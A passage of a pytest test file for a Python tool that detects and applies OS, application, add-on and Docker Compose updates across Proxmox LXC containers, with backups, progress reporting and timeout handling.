import http.server
import json
import shutil
import subprocess
import sys
import threading

import pytest

import lxc_collect as c

SAMPLE_SCRIPT = '''
RELEASE="v8.1.0"
if check_for_gh_release "OpenCloud" "opencloud-eu/opencloud" "${RELEASE}" "tested one by one"; then
  :
fi
if check_for_gh_release "my app" "owner/repo"; then :; fi
if check_for_gh_release "prefixed" "owner/prefixed" "" "" "web-v2"; then :; fi
if check_for_gh_release "${APP}" "owner/dynamic"; then :; fi
'''


# ---------------------------------------------------------------- parsing helpers

def test_parse_image():
    assert c.parse_image("nginx") == ("docker.io", "library/nginx", "latest", "nginx")
    assert c.parse_image("user/app:2") == ("docker.io", "user/app", "2", "user/app")
    assert c.parse_image("ghcr.io/o/app:1.2")[:3] == ("ghcr.io", "o/app", "1.2")
    assert c.parse_image("localhost:5000/x")[:2] == ("localhost:5000", "x")
    assert c.parse_image("nginx@sha256:abc") is None


def test_version_helpers():
    assert c.parse_version("release-5.2.4_v2.0.15", r"release-(\d+(?:\.\d+)+)") == "5.2.4"
    assert c.parse_version("v1.37.3") == "1.37.3"
    assert c.parse_version("no version here") is None
    assert c.version_key("1.10.0") > c.version_key("1.9.9")


@pytest.mark.parametrize("latest, installed, newer", [
    ("1.2.0", "1.2", False),          # same version, written differently
    ("1.2", "1.2.0", False),
    ("v1.3", "1.2.9", True),
    ("2.0.0", "2.0.0-rc1", True),     # the release follows its release candidate
    ("2.0.0-rc2", "2.0.0-rc1", True),
    ("2.0.0-rc1", "2.0.0", False),
    ("1.2.3-2", "1.2.3-1", True),     # packaging revision
    ("1.2.3", "1.2.4", False),        # never "update" to an older version
    ("abc", "def", True),             # not comparable: any difference counts
])
def test_is_newer(latest, installed, newer):
    assert c.is_newer(latest, installed) is newer
    assert c.strip_v("v1.2") == "1.2" and c.strip_v("verbose") == "verbose"


def test_clean_line_keeps_colors_and_collapses_spinners():
    assert c.clean_line("\x1b[33m[INFO]\x1b[0m hello\n") == "\x1b[33m[INFO]\x1b[0m hello"
    assert c.clean_line("spin 1\rspin 2\rspin 3\n") == "spin 3"
    assert c.clean_line("\x1b[?25lhidden cursor\x1b[2K\n") == "hidden cursor"
    assert c.clean_line("   \n") == ""


def test_script_components():
    components = {comp["name"]: comp for comp in c.script_components(SAMPLE_SCRIPT)}
    assert components["OpenCloud"]["pin"] == "v8.1.0"
    assert components["my app"]["pin"] == "" and components["my app"]["prefix"] == ""
    assert components["prefixed"]["prefix"] == "web-v2"
    assert "${APP}" not in components and len(components) == 3  # a name computed at run time is skipped


# ---------------------------------------------------------------- automatic detection

@pytest.fixture
def helper_script_env(monkeypatch):
    texts = {"ct/opencloud.sh": SAMPLE_SCRIPT, "tools/addon/filebrowser-quantum.sh": 'check_for_gh_release "filebrowser-quantum" "o/fb"'}
    tree = '{"tree": [{"path": "ct/opencloud.sh"}, {"path": "tools/addon/filebrowser-quantum.sh"}, {"path": "README.md"}]}'

    def fake_fetch(url, ttl, token=None):
        if "git/trees" in url:
            return tree
        return next((text for path, text in texts.items() if url.endswith(path)), None)

    monkeypatch.setattr(c, "cached_fetch", fake_fetch)
    monkeypatch.setattr(c, "release_target", lambda comp, token: comp["pin"] or {"o/fb": "v2.0.2-stable"}.get(comp["repo"]))


def fake_container(files):
    def pct_exec(ctid, script, timeout=120):
        import shlex
        wanted = shlex.split(script.split("for f in ", 1)[1].split("; do", 1)[0])
        return 0, "\n".join(f"{path}\t{files[path]}" for path in wanted if path in files)
    return pct_exec


def test_auto_detection_uses_the_pinned_version(helper_script_env, monkeypatch):
    monkeypatch.setattr(c, "pct_exec", fake_container({"/root/.opencloud": "7.4.0"}))
    app = c.auto_app_status("119", "opencloud", {}, {})
    assert (app["name"], app["installed"], app["latest"], app["update"]) == ("OpenCloud", "7.4.0", "8.1.0", True)
    monkeypatch.setattr(c, "pct_exec", fake_container({"/root/.opencloud": "8.1.0"}))
    assert c.auto_app_status("119", "opencloud", {}, {})["update"] is False


def test_auto_detection_matches_addons_by_normalized_name(helper_script_env, monkeypatch):
    monkeypatch.setattr(c, "pct_exec", fake_container({"/root/.filebrowser-quantum": "1.5.6-stable"}))
    app = c.auto_app_status("105", "filebrowserquantum", {}, {})
    assert (app["installed"], app["latest"], app["update"]) == ("1.5.6-stable", "2.0.2-stable", True)
    assert "tools/addon/filebrowser-quantum.sh" in app["update_cmd"] and app["addon"] == "filebrowser-quantum"
    monkeypatch.setattr(c, "pct_exec", fake_container({"/root/.opencloud": "7.4.0"}))
    assert "addon" not in c.auto_app_status("119", "opencloud", {}, {})   # a container script has `update`


def test_auto_detection_ignores_unrelated_containers(helper_script_env, monkeypatch):
    monkeypatch.setattr(c, "pct_exec", fake_container({}))
    assert c.auto_app_status("120", "opencloud", {}, {}) is None   # script matches, nothing installed here
    assert c.auto_app_status("121", "something-else", {}, {}) is None


def test_apt_application(monkeypatch):
    packages = ["tzdata 2026e → 2026f", "cloudflared 2026.10.4 → 2026.10.7"]
    app = c.apt_app_status("103", {"name": "cloudflared", "apt_package": "cloudflared"}, packages)
    assert (app["installed"], app["latest"], app["update"]) == ("2026.10.4", "2026.10.7", True)
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, ""))
    assert c.apt_app_status("103", {"apt_package": "cloudflared"}, [])["error"] == "package_not_installed"
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, "2026.10.4"))
    assert c.apt_app_status("103", {"apt_package": "cloudflared"}, [])["update"] is False
    assert c.apt_app_status("103", {"apt_package": "cloudflared"}, None)["error"] == "latest_version_unavailable"


def test_manual_application_errors_are_codes(monkeypatch):
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, "garbage"))
    assert c.app_status("1", {"version_file": "/x"}, "", {})["error"] == "installed_version_not_found"
    assert c.app_status("1", {}, "", {})["error"] == "missing_version_source"


def fake_reply(code, out):
    return lambda ctid, script, timeout=120: (code, out)


def test_os_updates_parses_apt_and_apk(monkeypatch):
    monkeypatch.setattr(c, "pct_exec", fake_reply(0, "Inst tzdata [2026e] (2026f Debian:13 [all])"))
    assert c.os_updates("1", "debian") == (1, ["tzdata 2026e → 2026f"])
    monkeypatch.setattr(c, "pct_exec", fake_reply(0, ""))
    assert c.os_updates("1", "debian") == (0, [])
    monkeypatch.setattr(c, "pct_exec", fake_reply(0, "musl-1.2.5-r1 x86_64 {musl} (MIT) [upgradable from: musl-1.2.5-r0]"))
    assert c.os_updates("1", "alpine") == (1, ["musl-1.2.5-r1"])


@pytest.mark.parametrize("osid", ["debian", "alpine"])
def test_os_updates_are_unknown_when_the_lists_cannot_be_refreshed(monkeypatch, osid):
    monkeypatch.setattr(c, "pct_exec", fake_reply(0, c.OS_CHECK_FAILED))
    assert c.os_updates("1", osid) == (None, [])
    monkeypatch.setattr(c, "pct_exec", fake_reply(124, ""))  # timed out
    assert c.os_updates("1", osid) == (None, [])


def test_an_unreachable_repository_is_an_error_for_apt():
    # Without the option, `apt-get update` exits with 0 and the container looks up to date.
    for script in (c.APT_CHECK_SCRIPT, c.UPGRADE_SCRIPT):
        assert "APT::Update::Error-Mode=any update" in script and script.count("update -qq") == 1


def test_an_application_from_apt_is_unknown_when_the_lists_are(monkeypatch):
    monkeypatch.setattr(c, "os_updates", lambda ctid, osid: (None, []))
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, "1.0"))
    monkeypatch.setattr(c, "docker_status", lambda *a: [])
    ct = c.collect_one(("103", "running", "x"), {"apps": {"103": {"name": "cf", "apt_package": "cf"}}}, {})
    assert ct["app"] == {"name": "cf", "error": "latest_version_unavailable"}


# ---------------------------------------------------------------- streaming

class Shipper:
    def __init__(self):
        self.text = ""

    def write(self, text):
        self.text += text


def python_command(code):
    return [sys.executable, "-c", code]


def test_run_gives_the_error_output_only_when_asked():
    command = python_command("import sys; print('out'); sys.stdout.flush(); sys.stderr.write('E: 401 Unauthorized')")
    assert c.run(command) == (0, "out")
    code, out = c.run(command, errors=True)
    assert code == 0 and out.splitlines() == ["out", "E: 401 Unauthorized"]


def test_stream_process_prefixes_lines_and_detects_errors():
    shipper = Shipper()
    code, last, saw_error = c.stream_process(
        python_command("print('one'); print('spin 1\\rspin 2'); print('[ERROR] boom')"), "[CT 7] ", shipper, 20)
    assert code == 0 and saw_error is True and last == "[ERROR] boom"
    assert "[CT 7] one" in shipper.text and "[CT 7] spin 2" in shipper.text and "spin 1" not in shipper.text


def test_stream_process_reports_the_exit_code_and_timeouts():
    assert c.stream_process(python_command("import sys; sys.exit(3)"), "", Shipper(), 20)[0] == 3
    assert c.stream_process(python_command("import time; time.sleep(30)"), "", Shipper(), 0.5)[0] == 124


@pytest.mark.skipif(not hasattr(c.os, "killpg") or shutil.which("bash") is None, reason="needs process groups and bash")
@pytest.mark.parametrize("script", [
    "sleep 30; echo late",                                   # bash waits for its child, which holds the output
    "trap '' TERM; sleep 30; sleep 30; echo late",           # ignores the request to stop: killed
    "setsid sleep 30 & sleep 30",                            # one of them left the group: not waited for
    "while :; do echo noise; done",                          # never silent
    "exec >&- 2>&-; sleep 30",                               # closed its output, still running
])
def test_a_command_and_its_children_never_outlive_the_limit(monkeypatch, script):
    monkeypatch.setattr(c, "KILL_GRACE", 0.5)
    started = c.time.monotonic()
    assert c.stream_process(["bash", "-c", script], "", Shipper(), 0.5)[0] == 124
    assert c.time.monotonic() - started < 5


@pytest.mark.skipif(not hasattr(c.os, "killpg") or shutil.which("bash") is None, reason="needs process groups and bash")
def test_a_service_left_running_does_not_hold_the_job(monkeypatch):
    monkeypatch.setattr(c, "KILL_GRACE", 0.5)
    started = c.time.monotonic()
    result = c.stream_process(["bash", "-c", "echo updated; setsid sleep 30 & exit 0"], "", Shipper(), 20)
    assert result == (0, "updated", False) and c.time.monotonic() - started < 5


@pytest.mark.skipif(not hasattr(c.os, "killpg") or shutil.which("bash") is None, reason="needs process groups and bash")
def test_a_command_stopped_by_the_limit_can_clean_up_first():
    shipper = Shipper()
    script = "trap 'echo released; exit 1' TERM; sleep 30 & wait"
    assert c.stream_process(["bash", "-c", script], "", shipper, 0.5)[0] == 124 and "released" in shipper.text


PROMPTING = (
    "import sys\n"
    "def ask(q):\n"
    "    sys.stdout.write(q); sys.stdout.flush()\n"
    "    line = sys.stdin.readline()\n"
    "    print('got ' + (line.strip() if line else 'EOF'))\n"
    "print('FileBrowser Quantum is already installed.')\n"
    "ask('  Uninstall FileBrowser Quantum? (y/N): ')\n"
    "ask('  Update FileBrowser Quantum? (y/N): ')\n"
    "ask('  Enter port number (Default: 8080): ')\n"
)


def test_stream_process_answers_the_questions_of_an_addon_script():
    shipper = Shipper()
    code, last, _ = c.stream_process(python_command(PROMPTING), "[CT 5] ", shipper, 20, answer=c.addon_answerer())
    assert code == 0 and last == "Enter port number (Default: 8080): got EOF"   # input closed after "Update?"
    lines = [line for line in shipper.text.splitlines() if "got" in line]
    assert [c.CSI_RE.sub("", line).rsplit("got ", 1)[1] for line in lines] == ["n", "y", "EOF"]
    assert "Uninstall FileBrowser Quantum? (y/N):" in shipper.text and "[answered n]" in shipper.text


@pytest.mark.parametrize("prompt, reply", [
    ("Uninstall FileBrowser Quantum? (y/N):", ("n", False)),
    ("Would you like to uninstall FileBrowser? (y/N):", ("n", False)),
    ("Update FileBrowser Quantum? (y/N):", ("y", True)),
    ("Would you like to update FileBrowser? (y/N):", ("y", True)),
    ("Update (1), Uninstall (2), Cancel (3)? [1/2/3]:", ("1", True)),
    ("Uninstall legacy FileBrowser and continue with Quantum install? (y/n):", ("n", False)),
    ("Also remove PostgreSQL database 'jellystat'? (y/N):", ("n", False)),
    ("Enable visitor uploads (second service on port 3001)? (y/N):", (None, True)),
    ("Enter port number (Default: 8080):", (None, True)),
    ("Origin URL (e.g., http://192.168.1.1):", (None, True)),
    ("Continue anyway on the Proxmox host? (y/N):", (None, True)),
    ("Installing FileBrowser Quantum", None),               # a spinner line, not a question
    ("Updating", None),
])
def test_addon_answers(prompt, reply):
    assert c.addon_answerer()(prompt) == reply


def test_addon_answers_stop_saying_no_after_three_times():
    answer = c.addon_answerer()
    assert [answer("Uninstall it? (y/N):") for _ in range(4)][-1] == (None, True)


def test_collector_version_comes_from_the_version_file():
    assert c.VERSION == open(c.Path(__file__).parent.parent / "VERSION", encoding="utf-8").read().strip()


# ---------------------------------------------------------------- progress reporting

class Recorder:
    def __init__(self):
        self.events = []

    def event(self, **fields):
        self.events.append(fields)


def test_collect_one_reports_every_step_in_order(monkeypatch):
    monkeypatch.setattr(c, "os_updates", lambda ctid, osid: (2, ["a", "b"]))
    monkeypatch.setattr(c, "container_info", lambda ctid: ("debian", True, None))
    monkeypatch.setattr(c, "auto_app_status", lambda *a: {"name": "App", "installed": "1", "latest": "1", "update": False})
    monkeypatch.setattr(c, "docker_status", lambda *a: [{"image": "x", "update": False}])
    recorder = Recorder()
    ct = c.collect_one(("100", "running", "app"), {}, {}, recorder)
    assert [(e["step"], e["state"]) for e in recorder.events] == [
        ("system", "running"), ("system", "done"), ("app", "running"), ("app", "done"), ("docker", "running"), ("docker", "done")]
    system_done = recorder.events[1]["data"]
    assert system_done["os_updates"] == 2 and system_done["helper_script"] is True
    assert recorder.events[3]["data"]["app"]["name"] == "App" and recorder.events[5]["data"]["docker"][0]["image"] == "x"
    assert ct["os_updates"] == 2 and ct["app"]["name"] == "App"


def test_collect_one_reports_nothing_for_a_stopped_container():
    recorder = Recorder()
    assert c.collect_one(("103", "stopped", "idle"), {}, {}, recorder) == {"ctid": 103, "name": "idle", "status": "stopped"}
    assert recorder.events == []


def test_progress_reporter_sends_batches_and_retries(monkeypatch):
    sent, failures = [], [True]

    def fake_call(config, method, path, body=None, timeout=15):
        if failures:
            failures.clear()
            raise OSError("server down")
        sent.append((path, body))

    monkeypatch.setattr(c, "server_call", fake_call)
    reporter = c.ProgressReporter({}, "run-1")
    reporter.event(type="start", containers=[])
    reporter.close()          # first flush fails, the final one delivers
    reporter._flush()
    assert sent and sent[0][0] == "/api/progress" and sent[0][1]["run"] == "run-1"
    assert sent[0][1]["events"][0]["type"] == "start"


# ---------------------------------------------------------------- requests made from the page

def pending_state(monkeypatch, pending):
    ran = []
    monkeypatch.setattr(c, "server_call", lambda *a, **k: pending)
    monkeypatch.setattr(c, "run_job", lambda config, job: ran.append(job["action"]))
    return ran


def test_nothing_requested_means_nothing_to_do(monkeypatch):
    ran = pending_state(monkeypatch, {"refresh": False, "job": None})
    assert c.handle_requests({}) == (False, None) and ran == []


def test_a_check_request_runs_a_collection(monkeypatch):
    ran = pending_state(monkeypatch, {"refresh": True, "job": None})
    assert c.handle_requests({}) == (True, None) and ran == []




def test_updates_are_followed_by_a_check(monkeypatch):
    # the service asks for the check itself when it records a system or application update
    ran = pending_state(monkeypatch, {"refresh": True, "refresh_ctids": [101], "job": {"action": "update_apps"}})
    assert c.handle_requests({}) == (True, [101]) and ran == ["update_apps"]


def test_an_unreachable_service_is_not_an_error(monkeypatch):
    def down(*args, **kwargs):
        raise OSError("down")
    monkeypatch.setattr(c, "server_call", down)
    assert c.handle_requests({}) == (False, None)


@pytest.mark.parametrize("only, checked", [(None, [100, 101, 102]), ([101, 999], [101])])
def test_after_an_update_only_its_containers_are_checked(monkeypatch, tmp_path, only, checked):
    config = tmp_path / "config.json"
    config.write_text('{"server_url": "http://x", "token": "t"}', encoding="utf-8")
    sent = {}
    monkeypatch.setattr(c, "CONFIG_PATH", str(config))
    monkeypatch.setattr(c, "run", lambda cmd, timeout=120: (0, ""))
    monkeypatch.setattr(c, "list_containers", lambda: [(str(n), "running", "x") for n in (100, 101, 102)])
    monkeypatch.setattr(c, "collect_one", lambda entry, *a: {"ctid": int(entry[0])})
    monkeypatch.setattr(c, "host_updates", lambda: {"count": 0})
    monkeypatch.setattr(c, "handle_requests", lambda config: (True, only))
    monkeypatch.setattr(c, "server_call", lambda config, method, path, body=None, timeout=15: sent.update({path: body}) or {})
    monkeypatch.setattr(c.sys, "argv", ["lxc_collect.py", "--if-requested"])
    c.main()
    report = sent["/api/report"]
    assert [ct["ctid"] for ct in report["containers"]] == checked
    assert report.get("partial") == only and ("host_updates" in report) is (only is None)
    assert [ct["ctid"] for ct in sent["/api/progress"]["events"][0]["containers"]] == checked


# ---------------------------------------------------------------- console per container

def test_finish_marker_is_recognizable_and_colored():
    shipper = Shipper()
    c.finish(shipper, 101, True)
    c.finish(shipper, 122, False, "boom")
    assert "[CT 101] \x1b[32;1m== finished: ok ==\x1b[0m\n" in shipper.text
    assert "[CT 122] boom\n" in shipper.text and "[CT 122] \x1b[31;1m== finished: failed ==\x1b[0m\n" in shipper.text


def test_banner_art_is_dropped_but_text_is_kept():
    art = r"print(r'  / /___/   / /___  _  __'); print(r' /_____/_/|_\____/  \____/ .___/'); print('Selected containers: 101')"
    shipper = Shipper()
    c.stream_process(python_command(art), "[CT 101] ", shipper, 20)
    assert shipper.text == "[CT 101] Selected containers: 101\x1b[0m\n"


def test_system_update_ends_each_container_with_a_marker(monkeypatch):
    monkeypatch.setattr(c, "stream_process", lambda *a, **k: (0, "done", False))
    shipper = Shipper()
    assert c.upgrade_one(101, "app", shipper)["ok"] is True
    assert "== finished: ok ==" in shipper.text
    monkeypatch.setattr(c, "stream_process", lambda *a, **k: (124, "", False))
    shipper = Shipper()
    assert c.upgrade_one(101, "app", shipper)["ok"] is False
    assert "timed out after 30 minutes" in shipper.text and "== finished: failed ==" in shipper.text


def test_skipped_containers_are_closed_in_the_console(monkeypatch):
    monkeypatch.setattr(c, "list_containers", lambda: [("7", "running", "other")])
    shipper = Shipper()
    results = c.upgrade_containers([5], {"upgrade_workers": 1}, shipper)
    assert results[0]["ok"] is False
    assert "[CT 5] container stopped or not found" in shipper.text and "[CT 5] \x1b[31;1m== finished: failed" in shipper.text


def test_application_update_closes_every_container(monkeypatch):
    monkeypatch.setattr(c, "cached_fetch", lambda *a, **k: "echo script")
    monkeypatch.setattr(c, "list_containers", lambda: [("100", "running", "a"), ("102", "running", "b")])
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout=120: (0 if int(ctid) == 100 else 1, ""))
    monkeypatch.setattr(c, "stream_process", lambda *a, **k: (0, "updated", False))
    shipper = Shipper()
    results = c.update_apps({"ctids": [100, 102], "backup": False}, {"app_update_workers": 1}, shipper)
    assert [r["ok"] for r in results] == [True, False]
    assert "[CT 100] \x1b[32;1m== finished: ok" in shipper.text          # updated
    assert "[CT 102] stopped, or no update command" in shipper.text and "[CT 102] \x1b[31;1m== finished: failed" in shipper.text


ADDON = {"name": "filebrowser-quantum", "installed": "1.5.6-stable", "latest": "2.1.0-stable", "update": True,
         "addon": "filebrowser-quantum", "source": "helper-script (auto)"}


def addon_env(monkeypatch, after=None, code=0, script="echo addon", update_cmd=False):
    """Fake container 105 that runs an add-on: what the detection finds before and after its script, and the run."""
    found = [dict(ADDON), after if after is not None else {**ADDON, "installed": "2.1.0-stable", "update": False}]
    calls = {"detect": [], "runs": [], "fetched": []}

    def fake_detect(ctid, name, config, cache):
        calls["detect"].append((ctid, name))
        return found[min(len(calls["detect"]) - 1, 1)]

    def fake_stream(cmd, prefix, shipper, timeout, env=None, answer=None):
        calls["runs"].append((cmd, answer))
        return code, "Updated FileBrowser Quantum", False

    monkeypatch.setattr(c, "auto_app_status", fake_detect)
    monkeypatch.setattr(c, "cached_fetch", lambda url, ttl, token=None: calls["fetched"].append(url) or script)
    monkeypatch.setattr(c, "stream_process", fake_stream)
    monkeypatch.setattr(c, "list_containers", lambda: [("105", "running", "filebrowserquantum")])
    monkeypatch.setattr(c, "pct_exec", lambda ctid, s, timeout=120: (0 if update_cmd else 1, ""))
    return calls


def test_an_addon_container_is_updated_with_its_own_script(monkeypatch):
    calls = addon_env(monkeypatch)
    shipper = Shipper()
    results = c.update_apps({"ctids": [105], "backup": False}, {"app_update_workers": 1}, shipper)
    assert results == [{"label": "CT 105 filebrowserquantum", "ok": True, "message": "filebrowser-quantum 2.1.0-stable"}]
    cmd, answer = calls["runs"][0]
    assert cmd[:4] == ["pct", "exec", "105", "--"] and answer is not None
    assert cmd[-6:] == ["env", "HOME=/root", "TERM=xterm", "bash", "-c", "echo addon"]
    assert calls["fetched"] == ["https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/"
                                "tools/addon/filebrowser-quantum.sh"]
    assert "sha256" in shipper.text and "[CT 105] \x1b[32;1m== finished: ok" in shipper.text


def test_an_addon_that_was_not_updated_is_a_failure(monkeypatch):
    addon_env(monkeypatch, after=dict(ADDON))         # the script exited with 0 but skipped the update
    result = c.update_apps({"ctids": [105]}, {}, Shipper())[0]
    assert result["ok"] is False and "1.5.6-stable installed, 2.1.0-stable expected" in result["message"]
    addon_env(monkeypatch, code=1)
    assert c.update_apps({"ctids": [105]}, {}, Shipper())[0]["ok"] is False


def test_an_addon_is_backed_up_only_once_it_is_known_to_need_it(monkeypatch):
    calls = addon_env(monkeypatch)
    order = []
    monkeypatch.setattr(c, "backup_container", lambda ctid, storage, shipper: order.append(("vzdump", ctid)) or True)
    c.update_apps({"ctids": [105], "backup": True}, {"backup_storage": "backup"}, Shipper())
    assert order == [("vzdump", 105)] and len(calls["runs"]) == 1
    calls_none = addon_env(monkeypatch)
    monkeypatch.setattr(c, "auto_app_status", lambda *a: None)       # nothing detected: no backup, no run
    order.clear()
    result = c.update_apps({"ctids": [105], "backup": True}, {"backup_storage": "backup"}, Shipper())[0]
    assert result["ok"] is False and result["message"] == c.NO_UPDATE_COMMAND and order == [] and not calls_none["runs"]


def test_addon_scripts_follow_the_pins_of_the_config(monkeypatch):
    addon_env(monkeypatch)
    pinned_official = {"update_apps_sha256": "0" * 64}
    result = c.update_apps({"ctids": [105]}, pinned_official, Shipper())[0]
    assert result["ok"] is False and "add-on script unavailable" in result["message"]
    import hashlib
    digest = hashlib.sha256(b"echo addon").hexdigest()
    ok = c.update_apps({"ctids": [105]}, {**pinned_official, "addon_sha256": {"filebrowser-quantum": digest}}, Shipper())
    assert ok[0]["ok"] is True
    calls = addon_env(monkeypatch)
    c.update_apps({"ctids": [105]}, {"scripts_ref": "a1b2c3d"}, Shipper())
    assert "/a1b2c3d/tools/addon/" in calls["fetched"][0]


def test_a_manual_entry_is_never_updated_as_an_addon(monkeypatch):
    calls = addon_env(monkeypatch)
    result = c.update_apps({"ctids": [105]}, {"apps": {"105": {"repo": "o/fb"}}}, Shipper())[0]
    assert result["ok"] is False and not calls["runs"] and not calls["detect"]


def test_chain_updates_an_addon_container(monkeypatch):
    calls = addon_env(monkeypatch)
    job = {"actions": ["update_apps"], "targets": {"update_apps": [105]}, "ctids": [105]}
    results = c.update_chain(job, {}, Shipper())
    assert results[0]["ok"] is True and results[0]["message"] == "applications: filebrowser-quantum 2.1.0-stable"
    assert calls["runs"][0][1] is not None


# ---------------------------------------------------------------- Docker stacks

INVENTORY = "\n".join([
    "web|/opt/web|/opt/web/compose.yml|/web-app-1|nginx:latest",
    "web|/opt/web|/opt/web/compose.yml|/web-db-1|postgres:16",
    "|||/manual|redis:7",
    "mail|/srv/mail|/srv/mail/a.yml,/srv/mail/b.yml|/mail-1|ghcr.io/o/mail:latest",
])


def test_inventory_splits_compose_stacks_from_manual_containers():
    stacks, unmanaged = c.parse_docker_inventory(INVENTORY)
    assert [s["project"] for s in stacks] == ["web", "mail"]
    assert stacks[0]["containers"] == ["web-app-1", "web-db-1"]
    assert stacks[1]["files"] == "/srv/mail/a.yml,/srv/mail/b.yml"
    assert unmanaged == ["manual (redis:7)"]
    assert c.parse_docker_inventory("NODOCKER") is None
    assert c.parse_docker_inventory("") == ([], [])


def test_compose_script_pulls_then_recreates_and_quotes_paths():
    stack = {"project": "my app", "workdir": "/opt/my app", "files": "/opt/my app/a.yml,/opt/my app/b.yml"}
    script = c.compose_script(stack)
    assert script.index(" pull ") < script.index(" up -d")
    assert "-p 'my app'" in script and "--project-directory '/opt/my app'" in script
    assert "-f '/opt/my app/a.yml' -f '/opt/my app/b.yml'" in script
    assert "compose file not found" in script and "docker-compose" in script  # a missing file is reported, v1 is a fallback


def docker_env(monkeypatch, inventory=INVENTORY, fail=()):
    """Fake the container: its Docker inventory, and every command run through stream_process."""
    commands = []
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout=120: (0, inventory))

    def fake_stream(cmd, prefix, shipper, timeout, env=None):
        commands.append(cmd)
        shipper.write(prefix + "output\n")
        code = 1 if any(word in " ".join(cmd) for word in fail) else 0
        return code, ("Total reclaimed space: 1.2GB" if "prune" in cmd else "ok"), False

    monkeypatch.setattr(c, "stream_process", fake_stream)
    return commands


def run_docker(**job):
    shipper = Shipper()
    result = c.update_docker_one(101, "app", {"ctids": [101], **job}, {"backup_storage": "backup"}, shipper)
    return result, shipper.text


def test_docker_update_updates_every_stack_then_removes_old_images(monkeypatch):
    commands = docker_env(monkeypatch)
    result, text = run_docker(cleanup=True)
    assert result["ok"] is True and "2 stack(s) updated, Total reclaimed space: 1.2GB" in result["message"]
    assert "1 container(s) not managed by Compose" in result["message"]
    assert len(commands) == 3 and commands[2][-3:] == ["image", "prune", "-f"]    # the cleanup comes last
    assert "update them by hand: manual (redis:7)" in text and "== stack web (web-app-1, web-db-1) ==" in text
    assert "== finished: ok ==" in text


def test_docker_update_keeps_old_images_when_cleanup_is_off(monkeypatch):
    commands = docker_env(monkeypatch)
    result, _ = run_docker(cleanup=False)
    assert result["ok"] is True and len(commands) == 2 and not any("prune" in cmd for cmd in commands)


def test_a_failed_stack_keeps_the_old_images(monkeypatch):
    commands = docker_env(monkeypatch, fail=("/srv/mail",))
    result, text = run_docker(cleanup=True)
    assert result["ok"] is False and result["message"] == "failed: mail"
    assert not any("prune" in cmd for cmd in commands)                            # nothing is deleted after a failure
    assert "stack mail failed" in text and "== finished: failed ==" in text and "old images kept" in text


def test_backup_runs_first_and_a_failed_backup_stops_everything(monkeypatch):
    commands = docker_env(monkeypatch)
    result, _ = run_docker(backup=True)
    assert commands[0][:2] == ["vzdump", "101"] and "backup" in commands[0] and result["ok"] is True
    commands = docker_env(monkeypatch, fail=("vzdump",))
    result, text = run_docker(backup=True, cleanup=True)
    assert result["ok"] is False and "backup failed" in result["message"]
    assert len(commands) == 1 and "== finished: failed ==" in text                # no stack was touched


def test_docker_update_reports_what_it_cannot_do(monkeypatch):
    docker_env(monkeypatch, inventory="NODOCKER")
    assert "not installed" in run_docker()[0]["message"]
    docker_env(monkeypatch, inventory="|||/manual|redis:7")
    result, text = run_docker()
    assert result["ok"] is False and "no running Docker Compose stack" in result["message"] and "redis:7" in text


def test_docker_update_of_several_containers(monkeypatch):
    docker_env(monkeypatch)
    monkeypatch.setattr(c, "list_containers", lambda: [("101", "running", "a"), ("102", "stopped", "b")])
    shipper = Shipper()
    results = c.update_docker({"ctids": [101, 102], "cleanup": False}, {"docker_update_workers": 1}, shipper)
    assert [(r["label"], r["ok"]) for r in results] == [("CT 101 a", True), ("CT 102", False)]
    assert "[CT 102] container stopped or not found" in shipper.text
    nostorage = c.update_docker({"ctids": [101], "backup": True}, {}, Shipper())
    assert nostorage[0]["label"] == "Backup" and nostorage[0]["ok"] is False


# ---------------------------------------------------------------- several updates in one job

def chain_env(monkeypatch, fail=(), inventory=INVENTORY):
    """Fake the host: containers 101 and 102 run, every command goes through stream_process and is recorded."""
    commands = docker_env(monkeypatch, inventory=inventory, fail=fail)
    monkeypatch.setattr(c, "list_containers", lambda: [("101", "running", "a"), ("102", "running", "b")])
    monkeypatch.setattr(c, "fetch_update_apps_script", lambda ref="main": "echo update")
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout=120: (0, inventory))
    return commands


def run_chain(job, config=None):
    shipper = Shipper()
    results = c.update_chain(job, {"backup_storage": "backup", **(config or {})}, shipper)
    return results, shipper.text


def test_chain_runs_the_steps_in_a_fixed_order(monkeypatch):
    commands = chain_env(monkeypatch)
    job = {"actions": ["update_docker", "upgrade_os"], "targets": {"update_docker": [101], "upgrade_os": [101]},
           "ctids": [101], "cleanup": False}
    results, text = run_chain(job, {"docker_update_workers": 1})
    assert results[0]["ok"] is True and results[0]["message"].startswith("system: ")
    assert text.index("== system ==") < text.index("== Docker stacks ==")
    assert commands[0][:4] == ["pct", "exec", "101", "--"] and "compose" in " ".join(commands[-1])  # system, then Docker
    assert text.count("== finished: ok ==") == 1             # one end marker per container, not per step


CHAIN = {"actions": ["upgrade_os", "update_docker"], "targets": {"upgrade_os": [101], "update_docker": [101]},
         "ctids": [101]}


def test_chain_backs_up_once_before_the_first_backed_up_step(monkeypatch):
    commands = chain_env(monkeypatch)
    results, _ = run_chain({**CHAIN, "backup": True, "backup_actions": ["upgrade_os", "update_docker"]})
    assert results[0]["ok"] is True
    assert commands[0][:2] == ["vzdump", "101"] and sum(cmd[0] == "vzdump" for cmd in commands) == 1


def test_chain_does_not_back_up_the_system_step_unless_asked(monkeypatch):
    commands = chain_env(monkeypatch)
    results, text = run_chain({**CHAIN, "backup": True, "backup_actions": ["update_docker"]})
    kinds = ["vzdump" if cmd[0] == "vzdump" else "compose" if "compose" in " ".join(cmd) else "system"
             for cmd in commands]
    assert results[0]["ok"] is True and kinds[:2] == ["system", "vzdump"] and set(kinds[2:]) == {"compose"}   # backed up right before Docker
    assert "backup before Docker stacks" in text
    commands.clear()
    results, text = run_chain({**CHAIN, "backup": False, "backup_actions": []})
    assert not any(cmd[0] == "vzdump" for cmd in commands) and "no backup" in text


def test_chain_with_only_the_system_backup_leaves_the_applications_alone(monkeypatch):
    commands = chain_env(monkeypatch)
    run_chain({**CHAIN, "backup": True, "backup_actions": ["upgrade_os"]})
    assert commands[0][:2] == ["vzdump", "101"] and sum(cmd[0] == "vzdump" for cmd in commands) == 1


def test_a_failed_backup_in_the_middle_keeps_what_was_done(monkeypatch):
